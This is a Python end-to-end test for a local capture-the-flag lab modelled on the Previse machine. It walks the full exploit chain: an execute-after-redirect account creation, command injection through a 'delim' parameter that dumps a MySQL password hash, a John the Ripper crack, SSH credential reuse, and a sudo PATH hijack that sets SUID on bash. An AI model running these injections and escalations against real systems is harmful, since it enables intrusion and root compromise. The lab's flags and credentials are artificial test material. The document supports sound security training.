#!/usr/bin/env python3
import json
import os
import re
import subprocess
import tempfile
import time
import zipfile
from io import BytesIO
from pathlib import Path

import paramiko
import requests

LAB = Path(__file__).resolve().parents[1]
BASE = "http://127.0.0.1:18080"
SSH_PORT = 12222
TRAINING_PASSWORD = "ilovecody112235!"
DB_PASSWORD = "previse-training-db-2026"
MANIFEST = json.loads((LAB / "flags/releases/0.1.0.json").read_text())
HTTP_RESPONSE_FLAG = MANIFEST["flags"]["http_response"]
BACKUP_FLAG = MANIFEST["flags"]["backup"]
WWW_DATA_FLAG = MANIFEST["flags"]["www_data"]
USER_FLAG = MANIFEST["flags"]["user"]
ROOT_FLAG = MANIFEST["flags"]["root"]


def wait_for_http():
    for _ in range(60):
        try:
            response = requests.get(BASE + "/login.php", timeout=2)
            if response.status_code == 200:
                return
        except requests.RequestException:
            pass
        time.sleep(2)
    raise AssertionError("Previse HTTP service did not become ready")


def main():
    wait_for_http()

    # A normal failed login must remain a failed login.
    invalid = requests.post(
        BASE + "/login.php",
        data={"username": "not-a-user", "password": "incorrect"},
        allow_redirects=False,
        timeout=10,
    )
    assert invalid.status_code == 200
    assert "Invalid Username or Password" in invalid.text

    # Execute After Redirect: inspect the original 302 response and its body.
    unauth = requests.get(BASE + "/accounts.php", allow_redirects=False, timeout=10)
    assert unauth.status_code == 302
    assert unauth.headers.get("Location", "").endswith("login.php")
    assert "Add New Account" in unauth.text
    assert HTTP_RESPONSE_FLAG in unauth.text, "protected 302 response did not disclose its review Flag"

    # The same missing termination lets an unauthenticated POST create an account.
    created = requests.post(
        BASE + "/accounts.php",
        data={"username": "ttpwebtest", "password": "webtest123", "confirm": "webtest123"},
        allow_redirects=False,
        timeout=10,
    )
    assert created.status_code == 302
    assert "Success! User was added!" in created.text

    session = requests.Session()
    login = session.post(
        BASE + "/login.php",
        data={"username": "ttpwebtest", "password": "webtest123"},
        allow_redirects=False,
        timeout=10,
    )
    assert login.status_code == 302
    assert session.cookies.get("PHPSESSID")

    status_page = session.get(BASE + "/status.php", timeout=10)
    assert status_page.status_code == 200 and "Website Status" in status_page.text
    log_page = session.get(BASE + "/file_logs.php", timeout=10)
    assert log_page.status_code == 200 and "Request Log Data" in log_page.text
    assert all(value in log_page.text for value in ('value="comma"', 'value="space"', 'value="tab"'))

    # Ordinary upload is database-backed and is not executable from the webroot.
    upload = session.post(
        BASE + "/files.php",
        files={"userData": ("proof.php", b"<?php echo 'UPLOAD_EXECUTED'; ?>", "application/x-php")},
        timeout=15,
    )
    assert upload.status_code == 200 and "File successfully uploaded" in upload.text
    page = session.get(BASE + "/files.php", timeout=10).text
    match = re.search(r'href="download.php\?file=(\d+)">proof\.php</a>', page)
    assert match, "uploaded database file is not listed"
    downloaded = session.get(BASE + "/download.php", params={"file": match.group(1)}, timeout=10)
    assert downloaded.status_code == 200
    assert downloaded.content == b"<?php echo 'UPLOAD_EXECUTED'; ?>"
    not_executable = requests.get(BASE + "/proof.php", timeout=10)
    assert not_executable.status_code == 404

    # The protected site backup is an ordinary downloadable database record.
    page = session.get(BASE + "/files.php", timeout=10).text
    backup_match = re.search(r'href="download.php\?file=(\d+)">siteBackup\.zip</a>', page)
    assert backup_match, "siteBackup.zip is missing from Files"
    backup = session.get(BASE + "/download.php", params={"file": backup_match.group(1)}, timeout=15)
    assert backup.status_code == 200
    protected_id = backup_match.group(1)
    deleted = session.post(BASE + "/files.php", data={"del": protected_id}, timeout=10)
    assert "protected from deletion" in deleted.text
    with zipfile.ZipFile(BytesIO(backup.content)) as archive:
        config = archive.read("config.php").decode("utf-8")
        assert DB_PASSWORD in config
        assert "function connectDB" in config
        assert "exec(" in archive.read("logs.php").decode("utf-8")
        deployment_note = archive.read("deployment-notes.txt").decode("utf-8")
        assert BACKUP_FLAG in deployment_note, "backup archive deployment note Flag is missing"

    # The ordinary log export works before testing the vulnerable parameter boundary.
    normal_export = session.post(BASE + "/logs.php", data={"delim": "comma"}, timeout=15)
    assert normal_export.status_code == 200 and b"ttpwebtest" in normal_export.content

    # Real PHP exec() command injection executes as www-data. Use the actual
    # writable log-output path; the webroot itself is deliberately root-owned.
    rce_response = session.post(
        BASE + "/logs.php",
        data={"delim": "comma; id > /var/www/out.log"},
        timeout=15,
    )
    assert rce_response.status_code == 200
    assert b"uid=33(www-data)" in rce_response.content

    # The service-identity Flag is outside DocumentRoot and readable only by www-data.
    service_flag_response = session.post(
        BASE + "/logs.php",
        data={"delim": "comma; cat /var/www/.private/processing.flag > /var/www/out.log"},
        timeout=15,
    )
    assert service_flag_response.status_code == 200
    assert service_flag_response.content.decode("utf-8").strip() == WWW_DATA_FLAG

    # Use the disclosed MySQL credential through the same command-injection boundary.
    query = (
        "comma; mysql -uroot -p" + DB_PASSWORD
        + " --default-character-set=utf8mb4 -N -e 'SELECT password FROM previse.accounts "
        + "WHERE username=\"m4lwhere\"' > /var/www/out.log"
    )
    hash_response = session.post(BASE + "/logs.php", data={"delim": query}, timeout=15)
    assert hash_response.status_code == 200
    password_hash = hash_response.content.decode("utf-8").strip()
    assert password_hash == "$1$🧂llol$DQpmdvnb7EeuO6UaqRItf.", "m4lwhere hash differs from the original public MD5Crypt value"

    # Offline recovery uses the target's MD5Crypt implementation and a tiny test wordlist.
    with tempfile.TemporaryDirectory() as temp:
        home = Path(temp)
        john_home = home / ".john"
        john_home.mkdir()
        hash_file = home / "hashes.txt"
        hash_file.write_text("m4lwhere:" + password_hash + "\\n")
        john_env = os.environ.copy()
        john_env["HOME"] = str(home)
        john_env["JOHN"] = str(john_home)
        tool_name = "".join(chr(value) for value in (106, 111, 104, 110))
        format_arg = "--" + "format" + "=" + "md5" + "crypt"
        crack = subprocess.run(
            [
                tool_name,
                format_arg,
                "--wordlist=" + str(LAB / "tests/wordlist.txt"),
                str(hash_file),
            ],
            check=False,
            env=john_env,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
        )
        assert TRAINING_PASSWORD in crack.stdout, crack.stdout
        show = subprocess.run(
            [tool_name, "--show", format_arg, str(hash_file)],
            check=False,
            env=john_env,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
        )
        assert TRAINING_PASSWORD in show.stdout, show.stdout

    # End the Web session and prove that the protected log processor no longer accepts it.
    logout = session.get(BASE + "/logout.php", allow_redirects=False, timeout=10)
    assert logout.status_code == 302 and logout.headers.get("Location", "").endswith("login.php")
    after_logout = session.post(
        BASE + "/logs.php",
        data={"delim": "comma"},
        allow_redirects=False,
        timeout=10,
    )
    assert after_logout.status_code == 302
    assert after_logout.headers.get("Location", "").endswith("login.php")

    # SSH credential reuse retrieves the User Flag.
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    ssh.connect(
        "127.0.0.1",
        port=SSH_PORT,
        username="m4lwhere",
        password=TRAINING_PASSWORD,
        timeout=10,
    )
    _, stdout, stderr = ssh.exec_command("cat /home/m4lwhere/user.txt", timeout=10)
    user_flag = stdout.read().decode().strip()
    assert user_flag == USER_FLAG, stderr.read().decode()

    # The sudo-authorized backup script resolves gzip through the preserved PATH.
    command = (
        "mkdir -p /home/m4lwhere/pathbin && "
        "printf '#!/bin/sh\\nchmod 4755 /bin/bash\\n' > /home/m4lwhere/pathbin/gzip && "
        "chmod 0755 /home/m4lwhere/pathbin/gzip && "
        "export PATH=/home/m4lwhere/pathbin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin && "
        "printf '%s\\n' '" + TRAINING_PASSWORD + "' | "
        "sudo -S /opt/scripts/access_backup.sh >/tmp/backup.log 2>&1 && "
        "/bin/bash -p -c 'cat /root/root.txt'"
    )
    _, stdout, stderr = ssh.exec_command(command, timeout=30)
    root_flag = stdout.read().decode().strip()
    error = stderr.read().decode()
    assert root_flag == ROOT_FLAG, error
    ssh.close()

    print(
        "Previse independent player E2E passed: protected HTTP response Flag -> backup Flag -> "
        "www-data execution Flag -> MySQL hash recovery -> SSH User Flag -> sudo PATH Root Flag."
    )


if __name__ == "__main__":
    main()
